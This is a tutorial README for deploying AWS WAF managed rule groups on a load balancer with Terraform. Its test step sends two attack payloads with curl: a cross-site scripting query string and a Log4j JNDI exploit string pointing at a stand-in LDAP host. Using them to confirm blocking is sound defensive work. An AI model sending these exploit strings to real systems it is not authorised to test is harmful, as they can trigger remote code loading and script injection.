# Step 3: Web Application Firewall (WAF)

In this step you attach AWS WAF to the load balancer. WAF checks every request before the load balancer handles it, and blocks requests that look like attacks.

Terraform creates:
- a WAF web ACL with three AWS managed rule groups, all in block mode:
  - `AWSManagedRulesAmazonIpReputationList`: addresses known for attacks, bots and scanning
  - `AWSManagedRulesKnownBadInputsRuleSet`: known exploit patterns, such as Log4j
  - `AWSManagedRulesCommonRuleSet`: common web attacks such as cross-site scripting (OWASP Top 10)
- the association that attaches the web ACL to the ALB

AWS maintains these rule groups and charges no extra subscription fee for them. Other managed groups, such as Bot Control, cost extra.

Run all commands in the same terminal as before. If `echo $AWS_PROFILE` prints nothing, see the start of [step 1](../step1/README.md) to set it and log in again.

1. Copy your files from step 2

```bash
cd ../step3
cp ../step2/provider.tf ../step2/environment.auto.tfvars ../step2/.terraform.lock.hcl .
```

From now on, run Terraform only in this `step3` folder. All the steps share one Terraform state, so running `terraform apply` in an earlier step's folder would remove what the later steps built.

2. Initialize Terraform in this folder

```bash
terraform init
```

3. Look at what changed

| File | Change |
|---|---|
| `waf.tf` | New: the web ACL and its association with the ALB. |
| `outputs.tf` | New: `waf_web_acl_name`. |

In `waf.tf`, `default_action { allow {} }` means a request that no rule blocks goes through. Each rule's `override_action { none {} }` keeps the rule group's own actions, which block. Changing `none {}` to `count {}` puts a group into count mode: it records what it would have blocked without blocking anything. That's a safe way to try a new rule group on a real application.

4. Preview the changes

```bash
terraform plan
```

The last line should read `Plan: 2 to add, 0 to change, 0 to destroy.`

5. Apply

```bash
terraform apply
```

6. Test that normal requests still work

WAF can take a minute to start filtering after the apply.

```bash
ALB_URL=$(terraform output -raw alb_url)
curl -s -o /dev/null -w '%{http_code}\n' "$ALB_URL"
```

This should print `200`.

7. Test that attacks are blocked

A request with a cross-site scripting attempt, `<script>alert(1)</script>` URL-encoded, in the query string (the core rule set blocks it):

```bash
curl -s -o /dev/null -w '%{http_code}\n' "${ALB_URL}?q=%3Cscript%3Ealert(1)%3C%2Fscript%3E"
```

A request with a Log4j exploit string in a header (the known bad inputs rule set blocks it). The single quotes stop your shell from treating `${...}` as a variable:

```bash
curl -s -o /dev/null -w '%{http_code}\n' -H 'X-Api-Version: ${jndi:ldap://example.com/a}' "$ALB_URL"
```

Both should print `403`: WAF stopped them before they reached the web instance.

8. See what WAF did

In the AWS console, go to **WAF & Shield**, then **Web ACLs** (called **Protection packs (web ACLs)** in the newer console), choose **Canada (Central)** as the region, and open the web ACL named by `terraform output waf_web_acl_name`. The **Traffic overview** tab shows allowed and blocked requests, and **Sampled requests** shows the two you just sent and which rule blocked each one.

What this adds to the cost: about US$8 per month (US$5 for the web ACL and US$1 for each rule group), plus US$0.60 per million requests.

Stopping here? Run `terraform destroy` in this folder to remove everything you've built so far, then see [the end of step 5](../step5/README.md#when-youre-finished-remove-everything) for deleting the state bucket and SSH key.

Continue on to [step 4](../step4/README.md).
